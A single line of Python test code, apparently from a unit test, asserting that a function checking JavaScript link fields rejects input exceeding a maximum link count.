    assert not sc.js_link_fields_only([_JS_INFO * (sc._MAX_JS_LINKS + 1)], low, uses)
